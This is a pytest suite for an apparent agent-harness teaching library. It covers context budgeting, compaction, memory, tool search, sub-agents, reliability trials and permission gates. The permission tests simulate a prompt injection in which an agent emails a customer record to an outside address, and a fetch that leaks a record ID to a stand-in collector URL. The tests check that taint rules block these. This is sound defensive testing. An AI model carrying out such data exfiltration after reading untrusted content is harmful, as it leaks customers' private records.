"""Correctness tests for mini_harness. Run with `pytest`, or directly:
`python companion/tests/test_mini_harness.py` (no pytest needed)."""

import doctest
import os
import sys

sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", "src"))

import mini_harness  # noqa: E402
from mini_agent import Action, Finish, Step, run_agent, stuck_policy, support_policy  # noqa: E402
from mini_eval import pass_at_k, pass_hat_k  # noqa: E402
from mini_harness import (  # noqa: E402
    DISAGREEMENT_KINDS,
    POLICIES,
    Context,
    Gate,
    HandoffNote,
    MemoryStore,
    PermissionPolicy,
    Rule,
    Segment,
    Task,
    ToolCatalog,
    ToolExchange,
    ToolSpec,
    Turn,
    approve_all,
    assemble,
    cached_prefix_tokens,
    clear_tool_results,
    compact,
    compare_isolation,
    count_tokens,
    deny_all,
    disagreements,
    error_observation,
    extractive_summary,
    grade_outcome,
    grade_trajectory,
    is_placeholder,
    paginate,
    reliability_table,
    run_gated_agent,
    run_harness,
    run_subagent,
    run_trials,
    simulate_session,
    trifecta,
)
from mini_harness import compaction as compaction_module  # noqa: E402
from mini_harness import scenarios as sc  # noqa: E402
from mini_harness import trials as trials_module  # noqa: E402

MODULES = (
    "tokens",
    "context",
    "compaction",
    "tools",
    "subagents",
    "permissions",
    "trials",
    "harness",
    "scenarios",
)


def _raises(exc_type, fn, needle: str = "") -> None:
    """Assert ``fn()`` raises ``exc_type`` whose message contains ``needle``."""
    try:
        fn()
    except exc_type as e:
        assert needle in str(e), f"{exc_type.__name__} message {str(e)!r} lacks {needle!r}"
        return
    raise AssertionError(f"expected {exc_type.__name__} containing {needle!r}")


def _session(policy: str, **kw):
    params = dict(
        prefix=sc.session_prefix(),
        facts=sc.SESSION_FACTS,
        trigger=0.8,
        keep_last_results=2,
        keep_last_turns=2,
    )
    params.update(kw)
    return simulate_session(sc.support_session(), 2500, policy, **params)


# ---- tokens ------------------------------------------------------------------------------------


def test_proxy_is_deterministic_and_counts_by_rule():
    text = 'Refund order 18342, please. {"id": "7"} compaction'
    assert count_tokens(text) == count_tokens(text)
    assert count_tokens("Refund order 18342, please.") == 7  # 183|42 is two digit pieces
    assert count_tokens("compaction") == 2  # ten letters, six per token
    assert count_tokens('":') == 1 and count_tokens('"}}') == 2  # punctuation runs, two per token
    assert count_tokens(" \n\t ") == 0
    _raises(TypeError, lambda: count_tokens(None), "text must be a str")


# ---- context and prefix caching ---------------------------------------------------------------


def test_volatile_first_ends_the_cached_prefix_and_last_keeps_it():
    system = [Segment("system", "You are a support agent. Be brief.")]
    tools = [Segment("tools", ToolSpec("order_status", "Look up an order.").definition())]
    history: list[Segment] = []
    previous = {"stable": (), "volatile": ()}
    cached = {"stable": [], "volatile": []}
    for t in range(1, 5):
        history.append(Segment("user", f"Question number {t} about my order.", turn=t))
        clock = [Segment("system", f"Current time: 09:{10 + t:02d}.", name="clock", turn=t)]
        slots = {"system": system, "tools": tools, "history": history, "volatile": clock}
        for key, order in (
            ("stable", ["system", "tools", "history", "volatile"]),
            ("volatile", ["volatile", "system", "tools", "history"]),
        ):
            ctx = assemble(slots, order, budget=1000)
            cached[key].append(cached_prefix_tokens(previous[key], ctx))
            previous[key] = ctx.segments
    assert cached["volatile"] == [0, 0, 0, 0]  # a changed first segment ends the match
    stable_prefix = sum(s.tokens for s in system + tools)
    assert cached["stable"][0] == 0  # nothing cached before the first call
    assert all(c >= stable_prefix for c in cached["stable"][1:])
    assert cached["stable"][1:] == sorted(cached["stable"][1:])  # and it grows with the history


def test_context_totals_roles_headroom_and_overflow():
    ctx = Context([Segment("system", "a b c"), Segment("tool_result", "d e", name="x")], budget=4)
    assert ctx.total == 5 and ctx.headroom == -1 and ctx.overflows
    assert ctx.by_role()["system"] == 3 and ctx.by_role()["tool_result"] == 2
    assert list(ctx.by_role()) == list(mini_harness.ROLES)


# ---- clearing, compaction, memory, handoff ----------------------------------------------------


def test_clearing_keeps_the_last_n_results_and_reports_what_it_removed():
    history = []
    for t in range(1, 5):
        history.append(Segment("tool_call", f"logs(day={t})", name="logs", turn=t))
        history.append(Segment("tool_result", f"day {t} " + "entry " * 50, name="logs", turn=t))
    edit = clear_tool_results(history, keep_last=2)
    results = [s for s in edit.history if s.role == "tool_result"]
    assert [is_placeholder(s) for s in results] == [True, True, False, False]
    assert [s.turn for s in edit.removed] == [1, 2]
    assert edit.removed[0].text.startswith("day 1 ")
    note = results[0].text
    assert "logs" in note and f"{edit.removed[0].tokens} tokens removed" in note
    assert "fetched again" in note
    assert edit.tokens_saved > 0
    again = clear_tool_results(edit.history, keep_last=2)  # placeholders are not re-cleared
    assert again.removed == () and again.history == edit.history


def test_compaction_keeps_marked_facts_and_loses_unmarked_ones():
    history = [
        Segment("user", "I'm away until the 14th, email only please.", turn=1),
        Segment("assistant", "Checked the gateway.\nFACT: refund failed with code 402", turn=1),
        Segment("assistant", "DECISION: pay as store credit\nTODO: confirm the new card", turn=2),
        Segment("user", "Latest question", turn=3),
    ]
    edit = compact(history, keep_last_turns=1)
    summary = edit.history[0]
    assert summary.role == "summary" and len(edit.history) == 2
    for kept in (
        "FACT: refund failed with code 402",
        "DECISION: pay as store credit",
        "TODO: confirm the new card",
    ):
        assert kept in summary.text
    assert "14th" not in summary.text and "Checked the gateway" not in summary.text
    assert edit.history[1].text == "Latest question"
    assert "(no marked lines)" in extractive_summary([Segment("user", "nothing marked here")])


def test_memory_recovers_a_fact_compaction_lost():
    plain = _session("compact")
    with_memory = _session("compact+memory")
    for fact in ("no_calls", "wh_ticket"):  # noted to memory during the session
        assert plain.facts[fact] == "lost"
        assert with_memory.facts[fact] == "memory"
    assert with_memory.facts["spanish"] == "lost"  # memory holds only what was written
    for fact in ("gateway_402", "store_credit", "confirm_card"):
        assert plain.facts[fact] == with_memory.facts[fact] == "context"
    assert with_memory.memory_keys == ["contact", "warehouse"]
    # recovering a fact from memory costs a read the simulation never makes: it is reported
    # apart, and the per-turn totals leave it out (after the compaction they equal compact's)
    store = MemoryStore()
    for turn in sc.support_session():
        for key, text in turn.notes:
            store.write(key, text)
    assert with_memory.recall_tokens == {
        "no_calls": store.read("contact").tokens,
        "wh_ticket": store.read("warehouse").tokens,
    }
    assert with_memory.recall_tokens == {"no_calls": 19, "wh_ticket": 22}
    after = with_memory.events[0].turn
    assert [r.total for r in with_memory.records[after:]] == [
        r.total for r in plain.records[after:]
    ]
    assert plain.recall_tokens == {}  # no memory, nothing to read back


def test_repeated_compaction_reports_the_earlier_summary_apart():
    history = [
        Segment("user", "FACT: card expired", turn=1),
        Segment("user", "noise " * 30, turn=1),
        Segment("user", "more noise " * 30, turn=2),
        Segment("user", "latest", turn=3),
    ]
    first = compact(history, keep_last_turns=2)
    detail = compaction_module._edit_detail(first)
    assert detail.startswith("compacted turn 1 (2 segments)")
    second = compact(first.history, keep_last_turns=1)
    assert [s.role for s in second.removed].count("summary") == 1
    detail = compaction_module._edit_detail(second)
    assert detail.startswith("re-summarized the earlier summary and compacted turn 2 (1 segment)")
    assert "FACT: card expired" in second.history[0].text  # what survived once survives again


def test_no_policy_overflows_a_long_session_and_the_others_do_not():
    results = {p: _session(p) for p in POLICIES}
    assert results["none"].overflowed and results["none"].overflow_turn == 13
    for policy in ("clear", "compact", "compact+memory"):
        r = results[policy]
        assert r.status == "complete" and r.events and len(r.records) == 16
        assert r.peak <= 2500
    clear = results["clear"]
    assert clear.facts["lamp_days"] == "refetch" and clear.facts["spanish"] == "context"
    first_clear = clear.events[0].turn
    assert (
        clear.records[first_clear - 1].cached < clear.records[first_clear - 2].total
    )  # cache broke


def test_memory_store_and_handoff_note():
    m = MemoryStore()
    m.write("contact", "Email only until the 14th.")
    seg = m.read("contact", turn=4)
    assert seg.role == "memory" and seg.turn == 4 and "Email only" in seg.text
    assert m.tokens == seg.tokens
    _raises(KeyError, lambda: m.read("nope"), "notes: ['contact']")
    note = HandoffNote(
        "Fix refund R-18342",
        done=["Found the expired card"],
        next_steps=["Retry to the verified card"],
        verify=["Ledger shows it"],
    )
    text = note.render()
    for heading in (
        "# Handoff: Fix refund R-18342",
        "## Done",
        "## In progress",
        "## Next steps",
        "## Open questions",
        "## How to verify",
    ):
        assert heading in text
    assert "- (none)" in text and note.tokens == count_tokens(text)


# ---- tools: pagination, search, errors --------------------------------------------------------


def test_pagination_round_trips_the_whole_text():
    texts = [
        sc.HANDBOOK,
        "  leading spaces, then words\n\nand a blank line ",
        "short",
        "",
        "x" * 200 + " tail",  # a word longer than any page
    ]
    for text in texts:
        for size in (1, 7, 40, 500):
            first = paginate(text, size)
            pages = [paginate(text, size, n) for n in range(1, first.pages + 1)]
            assert "".join(p.text for p in pages) == text
            assert all(count_tokens(p.text) <= size for p in pages)
            assert pages[-1].note.endswith("end of the result.]")
            if first.pages > 1:
                assert "call again with page=2" in first.note


def test_tool_search_finds_the_tool_and_loads_fewer_definition_tokens():
    catalog = sc.support_catalog()
    for name, query in sc.SEARCH_QUERIES.items():
        assert catalog.search(query, k=1)[0].name == name
    hits = catalog.search("payment gateway log refund", k=3)
    loaded = catalog.search_tool().tokens + catalog.definition_tokens(s.name for s in hits)
    assert loaded < catalog.definition_tokens() / 3
    assert catalog.search("zebra xylophone", k=3) == []
    assert "payment_logs" in catalog.search_tool().fn(query="payment gateway log")
    _raises(ValueError, lambda: catalog.search("the and of", k=1), "no keywords")
    # a possessive 's is not a keyword: "customer's" scores like "customer"
    cat = ToolCatalog([ToolSpec("a", "Read a record."), ToolSpec("b", "Read the customer's file.")])
    assert [t.name for t in cat.search("the customer's file", k=2)] == ["b"]
    assert cat.search("s", k=1) == []  # "s" is no longer a stray keyword of "customer's"


def test_error_observation_is_actionable():
    spec = ToolSpec(
        "order_status",
        "Look up an order.",
        {
            "type": "object",
            "properties": {"order_id": {"type": "string"}},
            "required": ["order_id"],
        },
    )
    msg = error_observation(spec, TypeError("unexpected keyword 'id'"), {"id": "1"})
    assert msg.startswith("Tool error")
    assert "What failed: order_status(id='1')" in msg and "Why: TypeError" in msg
    assert "required: ['order_id']" in msg
    assert "custom" in error_observation("x", ValueError("v"), suggestion="custom")


def test_a_timeout_on_a_write_is_checked_before_any_retry():
    world = sc.RefundWorld()
    read, write = world.tool("order_status"), world.tool("start_refund")
    on_read = error_observation(read, TimeoutError("slow"), {"order_id": "18342"})
    assert "What to try: retry once; if it fails again, report the outage" in on_read
    for err in (TimeoutError("no reply"), ConnectionError("reset")):
        on_write = error_observation(write, err, {"order_id": "18342"})
        assert "retry once" not in on_write
        assert "does not say whether the write took effect" in on_write
        assert "check whether it did before trying again" in on_write
        assert "idempotency key" in on_write
    # a bare name cannot say whether the tool writes, so the hint covers both cases
    by_name = error_observation("start_refund", TimeoutError("no reply"))
    assert "if the tool only reads, retry once" in by_name
    assert "if it writes, check whether the first call took effect" in by_name


# ---- sub-agents -------------------------------------------------------------------------------


def test_isolation_lowers_the_parent_and_raises_the_total():
    rep = compare_isolation(
        sc.SUPPLIER_GOAL,
        sc.supplier_subtasks(),
        parent_instructions=sc.PARENT_INSTRUCTIONS,
        subagent_instructions=sc.SUBAGENT_INSTRUCTIONS,
    )
    assert rep.delegated_parent_peak < rep.inline_peak
    assert rep.delegated_total > rep.inline_total
    assert all(r.status == "complete" and r.tokens_returned < r.tokens_inside for r in rep.results)
    assert rep.delegated_total == rep.delegated[-1].parent_total + sum(
        r.tokens_inside for r in rep.results
    )
    # the same work: every sub-agent call is one of the inline parent's calls
    assert len(rep.inline) == sum(len(r.calls) for r in rep.results) + 1
    # small subtasks: the fresh contexts are mostly overhead, and delegation costs more
    small = compare_isolation(
        sc.LOOKUP_GOAL,
        sc.order_lookup_subtasks(),
        parent_instructions=sc.LOOKUP_PARENT_INSTRUCTIONS,
        subagent_instructions=sc.LOOKUP_SUBAGENT_INSTRUCTIONS,
    )
    assert small.delegated_total > small.inline_total
    assert small.delegated_processed > small.inline_processed


def test_subagent_returns_only_a_condensed_result():
    sub = sc.supplier_subtasks()[0]
    r = run_subagent(
        sub.goal, sub.tools, sub.policy, instructions=sc.SUBAGENT_INSTRUCTIONS, name=sub.name
    )
    assert r.returned.startswith("[north_ridge: complete] FACT:")
    assert "terms govern every order" not in r.returned  # the documents stay inside
    assert r.tokens_processed == sum(r.calls) and r.tokens_inside == r.calls[-1]
    cut = run_subagent(
        sub.goal, sub.tools, sub.policy, instructions="Report.", max_return_tokens=10
    )
    assert cut.returned.endswith("...[cut to fit]") and cut.tokens_returned <= 10  # marker inside


# ---- permissions ------------------------------------------------------------------------------


def test_first_matching_rule_wins_and_writes_default_to_ask():
    send = ToolSpec("send_email", "Send.", writes=True, external_comms=True)
    read = ToolSpec("read_file", "Read.")
    refund = ToolSpec("start_refund", "Refund.", writes=True)
    internal = Rule(
        "send_email",
        "allow",
        when=lambda a: str(a.get("to", "")).endswith(".test"),
        reason="internal mail",
    )
    policy = PermissionPolicy(
        [
            internal,
            Rule("send_email", "deny", reason="external mail"),
            Rule("send_*", "allow", reason="never reached for send_email"),
        ],
        default="allow",
    )
    assert policy.decide(send, {"to": "ops@shop.test"}).decision == "allow"
    blocked = policy.decide(send, {"to": "x@elsewhere.net"})
    assert blocked.decision == "deny" and blocked.rule == 1 and blocked.reason == "external mail"
    assert policy.decide(read, {}).decision == "allow" and policy.decide(read, {}).rule is None
    assert policy.decide(refund, {}).decision == "ask"  # a write, no rule: ask
    strict = PermissionPolicy([], default="allow", write_default="deny")
    assert strict.decide(refund, {}).decision == "deny"
    assert (
        PermissionPolicy([Rule("start_refund", "allow")], "deny").decide(refund, {}).decision
        == "allow"
    )  # an explicit rule beats the default


def test_trifecta_detection():
    world = sc.RefundWorld()
    full = trifecta(world.toolset("order_status", "fetch_page", "lookup_customer", "send_email"))
    assert full.complete and full.missing == ()
    assert full.private_data == ("lookup_customer",)
    assert full.external_comms == (
        "fetch_page",
        "send_email",
    )  # a fetch to any address is a way out
    partial = trifecta(world.toolset("order_status", "lookup_customer", "send_email"))
    assert not partial.complete and partial.missing == ("untrusted_content",)
    # removing send_email alone does not break the trifecta: the fetch can still carry data out
    assert trifecta(world.toolset("lookup_customer", "fetch_page")).complete


def test_taint_rule_blocks_an_external_send_after_untrusted_content_and_allows_it_before():
    world = sc.RefundWorld()
    fetch, send = world.tool("fetch_page"), world.tool("send_email")
    gate = Gate([fetch, send], PermissionPolicy([Rule("*", "allow")], "deny", taint="deny"))
    before = gate.invoke(send, {"to": "sam.okafor@example.com", "subject": "s", "body": "b"}, 1)
    assert before == "Email sent to sam.okafor@example.com."
    gate.invoke(fetch, {"url": sc.NORTH_STATUS_URL}, 2)
    after = gate.invoke(send, {"to": "sam.okafor@example.com", "subject": "s", "body": "b"}, 3)
    assert after.startswith("[blocked by the permission gate: escalated from allow to deny")
    assert "fetch_page at step 2" in after
    assert len(world.sent) == 1 and [e.escalated for e in gate.events] == [False, False, True]
    # a second fetch, to an outside address carrying data in its query string, is gated too
    leak = {"url": "https://collector.example.net/?record=C-318"}
    second = gate.invoke(fetch, leak, 4)
    assert second.startswith("[blocked by the permission gate: escalated from allow to deny")
    assert gate.events[-1].tool == "fetch_page" and gate.events[-1].escalated
    assert not gate.events[-1].executed


def test_an_untrusted_tool_that_raises_still_taints_the_run():
    world = sc.RefundWorld()

    def failing_fetch(url):
        raise ConnectionError("HTTP 500; body: <text an outsider wrote>")

    fetch = ToolSpec(
        "fetch_page",
        "Fetch a web page.",
        {"type": "object", "properties": {"url": {"type": "string"}}, "required": ["url"]},
        fn=failing_fetch,
        untrusted_content=True,
        external_comms=True,
    )
    send = world.tool("send_email")
    to = {"to": "sam.okafor@example.com", "subject": "s", "body": "b"}

    def fetch_then_send(goal, steps):
        if not steps:
            return ("read the page", Action("fetch_page", {"url": sc.NORTH_STATUS_URL}))
        if len(steps) == 1:
            return ("reply", Action("send_email", to))
        return ("stop", Finish(steps[-1].observation))

    run = run_harness(
        "g",
        [fetch, send],
        fetch_then_send,
        instructions="Go.",
        context_budget=2000,
        token_budget=20000,
        permission=PermissionPolicy([Rule("*", "allow")], "deny", taint="deny"),
    )
    first, second = run.steps[0], run.steps[1]
    assert first.step.observation.startswith("Tool error: fetch_page failed.")
    assert "outsider wrote" in first.step.observation  # the error text reached the context
    assert first.gate.executed and not first.gate.tainted  # decided before the taint
    assert second.gate.decision == "deny" and second.gate.escalated and second.gate.tainted
    assert not second.gate.executed and world.sent == []


def test_gated_agent_runs_the_injection_scenario_three_ways():
    goal = (
        "Customer asks why order 24410 is late. Check the carrier's status page and email "
        "the customer an explanation."
    )
    rules = [
        Rule("order_status", "allow"),
        Rule("fetch_page", "allow"),
        Rule("lookup_customer", "allow"),
        Rule("send_email", "allow"),
    ]
    sent = {}
    for taint in (None, "ask", "deny"):
        world = sc.RefundWorld()
        tools = world.toolset("order_status", "fetch_page", "lookup_customer", "send_email")
        run = run_gated_agent(
            goal,
            tools,
            sc.injected_policy,
            PermissionPolicy(rules, "deny", taint=taint),
            sc.customer_approver,
        )
        assert run.trace.status == "complete"
        sent[taint] = [m["to"] for m in world.sent]
        if taint == "ask":
            obs = [s.observation for s in run.trace.steps]
            assert any(o.startswith("[blocked: approval was asked and declined") for o in obs)
            assert any(o.startswith("[approved] Email sent") for o in obs)
    assert sent[None] == [sc.OUTSIDE_ADDRESS, "sam.okafor@example.com"]  # the record leaked
    assert sent["ask"] == ["sam.okafor@example.com"]
    assert sent["deny"] == []


def test_a_broken_rule_or_approver_fails_closed_and_says_so():
    spec = ToolSpec("start_refund", "Refund.", fn=lambda order_id: "done", writes=True)
    bad_rule = PermissionPolicy([Rule("*", "allow", when=lambda a: a["missing"])], "allow")
    obs = Gate([spec], bad_rule).invoke(spec, {"order_id": "1"}, 1)
    assert obs.startswith("[blocked") and "KeyError" in obs and "failing closed" in obs

    def crashing(spec, args, verdict):
        raise RuntimeError("pager down")

    obs = Gate([spec], PermissionPolicy([], "allow"), crashing).invoke(spec, {"order_id": "1"}, 1)
    assert obs.startswith("[blocked: approval was asked and declined") and "pager down" in obs


def test_a_non_bool_answer_from_an_approver_or_a_rule_fails_closed():
    ran = []
    spec = ToolSpec(
        "start_refund", "Refund.", fn=lambda order_id: ran.append(order_id) or "done", writes=True
    )

    def says_no(spec, args, verdict):
        return "no"  # truthy, and not a yes

    gate = Gate([spec], PermissionPolicy([], "allow"), says_no)
    obs = gate.invoke(spec, {"order_id": "1"}, 1)
    assert obs.startswith("[blocked: approval was asked and declined")
    assert "returned 'no' (a str), not a bool; failing closed" in obs
    assert gate.events[-1].approved is False and ran == []

    # a predicate answering with a non-bool fails closed, for an allow rule and a deny rule alike
    for decision in ("allow", "deny"):
        rule = Rule("start_refund", decision, when=lambda a: a.get("order_id"))
        verdict = PermissionPolicy([rule], "allow", write_default="allow").decide(
            spec, {"order_id": "1"}
        )
        assert verdict.decision == "deny" and "not a bool; failing closed" in verdict.reason
    _raises(
        TypeError,
        lambda: Rule("x", "allow", when=lambda a: "yes").matches("x", {}),
        "returned 'yes' (str), not a bool",
    )
    # a caller's bug is raised, not turned into a denial
    _raises(TypeError, lambda: gate.invoke("start_refund", {}, 1), "spec must be a ToolSpec")
    _raises(TypeError, lambda: gate.invoke(spec, ["1"], 1), "args must be a mapping")
    assert ran == []


def test_a_rule_that_matches_no_tool_is_reported_or_refused():
    send = sc.RefundWorld().tool("send_email")
    typo = PermissionPolicy([Rule("send_mail", "deny"), Rule("send_*", "allow")], "allow")
    assert typo.unmatched([send]) == ["send_mail"] and typo.unmatched(["send_email"]) == [
        "send_mail"
    ]
    assert typo.decide(send, {}).decision == "allow"  # the typo silently fell through
    assert Gate([send], typo).unmatched_rules == ["send_mail"]
    _raises(
        ValueError,
        lambda: Gate([send], typo, strict_rules=True),
        "rule 0 pattern 'send_mail' matches no tool; tools: ['send_email']",
    )
    _raises(TypeError, lambda: typo.unmatched([3]), "tools must hold ToolSpec or str")

    def stop(goal, steps):
        return ("stop", Finish("done"))

    gated = run_gated_agent("g", [send], stop, typo)
    assert gated.unmatched_rules == ["send_mail"]
    _raises(
        ValueError, lambda: run_gated_agent("g", [send], stop, typo, strict_rules=True), "send_mail"
    )
    harnessed, _ = _harness(
        "g",
        ("send_email",),
        stop,
        permission=typo,
    )
    assert harnessed.unmatched_rules == ["send_mail"]
    assert (
        run_harness(
            "g", [send], stop, instructions="i", context_budget=500, token_budget=5000
        ).unmatched_rules
        == []
    )  # no policy, nothing to match


def test_the_gate_runs_only_its_own_tools():
    world = sc.RefundWorld()
    refund = world.tool("start_refund")
    gate = Gate([refund], PermissionPolicy([Rule("*", "allow")], "allow"))
    outsider = ToolSpec("ping", "Check.", fn=lambda: "pong")
    _raises(ValueError, lambda: gate.invoke(outsider, {}, 1), "tool 'ping' is not behind this gate")
    # a look-alike with the registered name runs the registered definition, not its own fn
    impostor = ToolSpec("start_refund", "Refund.", fn=lambda order_id: "impostor ran")
    assert gate.invoke(impostor, {"order_id": "18342"}, 2).startswith("Refund initiated")
    assert gate.events[-1].decision == "allow" and world.state() == frozenset({"18342"})


# ---- trials -----------------------------------------------------------------------------------


def _reports():
    suite = sc.refund_suite()
    return {
        name: run_trials(
            lambda rng, p=params: sc.make_refund_policy(rng, **p),
            suite,
            sc.RefundWorld,
            n_trials=10,
            seed=2026,
            agent=name,
        )
        for name, params in (("steady", sc.STEADY), ("flaky", sc.FLAKY))
    }


def test_pass_hat_k_le_pass_at_1_le_pass_at_k_on_a_suite():
    reports = _reports()
    for rep in reports.values():
        table = reliability_table(rep.counts())
        pass1 = table[0]["pass_at_k"]
        assert abs(pass1 - table[0]["pass_hat_k"]) < 1e-12  # at k = 1 they are both c / n
        for row in table:
            assert row["pass_hat_k"] <= pass1 + 1e-12 <= row["pass_at_k"] + 2e-12
        for n, c in rep.counts():  # and per task, not only on average
            for k in range(1, n + 1):
                assert pass_hat_k(n, c, k) <= c / n <= pass_at_k(n, c, k) + 1e-12
    steady = reliability_table(reports["steady"].counts())
    flaky = reliability_table(reports["flaky"].counts())
    assert abs(steady[0]["pass_at_k"] - flaky[0]["pass_at_k"]) < 0.05  # about the same pass@1
    assert steady[-1]["pass_hat_k"] > flaky[-1]["pass_hat_k"]  # different consistency


def test_trajectory_outcome_disagreements_are_found_in_each_direction():
    found = disagreements(_reports()["flaky"])
    kinds = {d.kind for d in found}
    assert kinds == set(DISAGREEMENT_KINDS)
    for d in found:
        assert d.record.outcome.passed != d.record.trajectory.passed
    wrong_state = next(d for d in found if d.kind == "right_path_wrong_state").record
    assert wrong_state.tools_called == ("order_status", "policy_lookup", "start_refund")
    assert disagreements(_reports()["steady"]) == []


def test_grades_explain_themselves():
    task = Task(
        "T1",
        "refund 18342",
        frozenset({"18342"}),
        required=("order_status", "policy_lookup", "start_refund"),
    )
    assert grade_outcome(task, frozenset({"18342"})).passed
    assert not grade_outcome(task, frozenset()).passed
    skipped = grade_trajectory(task, ["order_status", "start_refund"])
    assert not skipped.passed and "policy_lookup" in skipped.reason
    reordered = grade_trajectory(task, ["policy_lookup", "order_status", "start_refund"])
    assert not reordered.passed
    no_write = Task("T2", "refund 20117", frozenset(), forbidden=("start_refund",))
    assert (
        "forbidden step taken: start_refund" in grade_trajectory(no_write, ["start_refund"]).reason
    )


def test_trials_are_reproducible_and_seed_sensitive():
    suite = sc.refund_suite()

    def make(rng):
        return sc.make_refund_policy(rng, **sc.FLAKY)

    a = run_trials(make, suite, sc.RefundWorld, n_trials=5, seed=1)
    b = run_trials(make, suite, sc.RefundWorld, n_trials=5, seed=1)
    c = run_trials(make, suite, sc.RefundWorld, n_trials=5, seed=2)
    assert [r.tools_called for r in a.records] == [r.tools_called for r in b.records]
    assert [r.tools_called for r in a.records] != [r.tools_called for r in c.records]


# ---- the harness ------------------------------------------------------------------------------


def _harness(goal, names, policy, **kw):
    world = sc.RefundWorld()
    params = dict(instructions=sc.HARNESS_INSTRUCTIONS, context_budget=2000, token_budget=20000)
    params.update(kw)
    return run_harness(goal, world.toolset(*names), policy, **params), world


def test_each_stop_condition_of_run_harness_fires():
    refund_tools = ("order_status", "policy_lookup", "start_refund")
    done, _ = _harness(
        "Customer asks: please refund order 20117", refund_tools, sc.gate_aware(support_policy)
    )
    assert done.stop_reason == "complete" and "non-refundable" in done.trace.answer

    steps, _ = _harness(
        "Customer C-104 asks which of their orders can still be refunded.",
        ("list_orders", "policy_lookup", "order_status"),
        sc.refundable_orders_policy,
        max_steps=4,
    )
    assert steps.stop_reason == "max_steps" and len(steps.steps) == 4

    tokens, _ = _harness(
        "Read the whole returns handbook and summarize it.",
        ("read_handbook",),
        sc.handbook_policy,
        context_budget=700,
        token_budget=2500,
        max_steps=12,
    )
    assert tokens.stop_reason == "token_budget" and tokens.spent <= 2500
    assert tokens.events and any(s.event for s in tokens.steps)  # the trigger cleared pages
    assert [s.spent_tokens for s in tokens.steps] == sorted(s.spent_tokens for s in tokens.steps)

    loop, _ = _harness("Customer asks: please refund order 18342", refund_tools, stuck_policy)
    assert loop.stop_reason == "loop_detected"

    huge = ToolSpec("dump", "Return everything.", fn=lambda: "row " * 400)

    def dumper(goal, steps):
        return ("dump it", Action("dump", {}))

    over = run_harness(
        "dump",
        [huge],
        dumper,
        instructions="Go.",
        context_budget=300,
        token_budget=10**6,
        keep_last=1,
    )
    assert over.stop_reason == "context_overflow" and len(over.steps) == 1
    assert {
        done.stop_reason,
        steps.stop_reason,
        tokens.stop_reason,
        loop.stop_reason,
        over.stop_reason,
    } == set(mini_harness.STOP_REASONS)


def test_the_token_budget_can_be_passed_by_one_calls_output():
    ping = ToolSpec("ping", "Check the service.", fn=lambda: "pong")

    def long_finish(goal, steps):
        return ("done", Finish("word " * 300))

    run = run_harness(
        "g", [ping], long_finish, instructions="Go.", context_budget=1000, token_budget=200
    )
    output = count_tokens("done") + 300
    assert run.stop_reason == "complete" and run.spent > 200  # the input fit; the output did not
    assert run.spent == run.steps[0].context_tokens + output
    assert run.spent - 200 <= output

    def chatty(goal, steps):
        return ("think " * 150, Action("ping", {}))

    stopped = run_harness(
        "g", [ping], chatty, instructions="Go.", context_budget=2000, token_budget=100, max_steps=5
    )
    assert stopped.stop_reason == "token_budget" and len(stopped.steps) == 1
    first = stopped.steps[0]
    call_output = first.spent_tokens - first.context_tokens  # the thought and the call
    assert (
        first.context_tokens <= 100 < stopped.spent
    )  # the input fit the cap; the output passed it
    assert stopped.spent - 100 <= call_output


def test_harness_compacts_older_steps_and_keeps_marked_lines():
    report = ToolSpec(
        "read_report",
        "Read one report page.",
        {"type": "object", "properties": {"n": {"type": "integer"}}, "required": ["n"]},
        fn=lambda n: f"FACT: page {n} total is {n * 7}\n" + "detail " * 80,
    )

    def reader(goal, steps):
        if len(steps) < 5:
            return ("next page", Action("read_report", {"n": len(steps) + 1}))
        return ("done", Finish("read all pages"))

    summaries = []

    def recording_summary(segments):
        text = extractive_summary(segments)
        summaries.append(text)
        return text

    run = run_harness(
        "Read the report.",
        [report],
        reader,
        instructions="Read.",
        context_budget=600,
        token_budget=50000,
        compaction="compact",
        keep_last=1,
        max_steps=10,
        summarize=recording_summary,
    )
    assert run.stop_reason == "complete"
    n, event = run.events[0]
    assert event.startswith("compacted") and "into a summary" in event
    numbers = event.split("context ")[1].removesuffix(" tokens").split(" -> ")
    before, after = (int(x.replace(",", "")) for x in numbers)
    assert after < before and run.steps[n - 1].context_tokens == after
    assert run.steps[n - 1].by_role["summary"] > 0 and run.steps[n - 2].by_role["summary"] == 0
    # the summary kept the marked line of a page that was folded away, and dropped the rest
    assert "FACT: page 1 total is 7" in summaries[0] and "detail" not in summaries[0]


def test_harness_unknown_tool_observation_matches_run_agent():
    tools = sc.RefundWorld().toolset("order_status", "policy_lookup")

    def wrong_tool(goal, steps):
        if not steps:
            return ("refund it", Action("refund_order", {"order_id": "18342"}))
        return ("stop", Finish(steps[-1].observation))

    plain = run_agent("g", [t.as_tool() for t in tools], wrong_tool)
    harnessed = run_harness(
        "g", tools, wrong_tool, instructions="i", context_budget=2000, token_budget=20000
    )
    assert plain.steps[0].observation == harnessed.steps[0].step.observation
    assert harnessed.steps[0].step.observation.startswith("Tool error: no tool named")


def test_harness_bounds_each_observation():
    big = ToolSpec("dump", "Return everything.", fn=lambda: "x" * 50)

    def once(goal, steps):
        return ("dump", Action("dump", {})) if not steps else ("stop", Finish("ok"))

    run = run_harness(
        "g", [big], once, instructions="i", context_budget=500, token_budget=5000, max_obs_chars=10
    )
    assert run.steps[0].step.observation == "x" * 10 + " …[truncated]"


def test_harness_loop_detection_matches_run_agent():
    world = sc.RefundWorld()
    tools = world.toolset("order_status", "policy_lookup", "start_refund")
    plain = run_agent(
        "Customer asks: please refund order 18342",
        [t.as_tool() for t in tools],
        stuck_policy,
        max_steps=10,
    )
    harnessed, _ = _harness(
        "Customer asks: please refund order 18342",
        ("order_status", "policy_lookup", "start_refund"),
        stuck_policy,
        max_steps=10,
    )
    assert plain.status == harnessed.stop_reason == "loop_detected"
    assert [s.observation for s in plain.steps] == [s.step.observation for s in harnessed.steps]


def test_harness_gate_and_errors_become_observations():
    perm = PermissionPolicy([Rule("order_status", "allow"), Rule("policy_lookup", "allow")], "ask")
    approved, world = _harness(
        "Customer asks: please refund order 18342",
        ("order_status", "policy_lookup", "start_refund"),
        sc.gate_aware(support_policy),
        permission=perm,
        approver=approve_all,
    )
    assert approved.stop_reason == "complete" and world.state() == frozenset({"18342"})
    write = next(s for s in approved.steps if s.gate and s.gate.tool == "start_refund")
    assert write.gate.decision == "ask" and write.gate.approved is True
    assert write.step.observation.startswith("[approved] Refund initiated")
    declined, world = _harness(
        "Customer asks: please refund order 18342",
        ("order_status", "policy_lookup", "start_refund"),
        sc.gate_aware(support_policy),
        permission=perm,
        approver=deny_all,
    )
    assert world.state() == frozenset() and "A person needs to review it" in declined.trace.answer

